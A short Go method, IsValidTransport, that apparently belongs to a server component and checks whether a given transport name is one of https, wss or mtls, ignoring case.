func (server *Server) IsValidTransport(value string) bool {
	return slices.Contains([]string{"https", "wss", "mtls"}, strings.ToLower(value)) == true
}
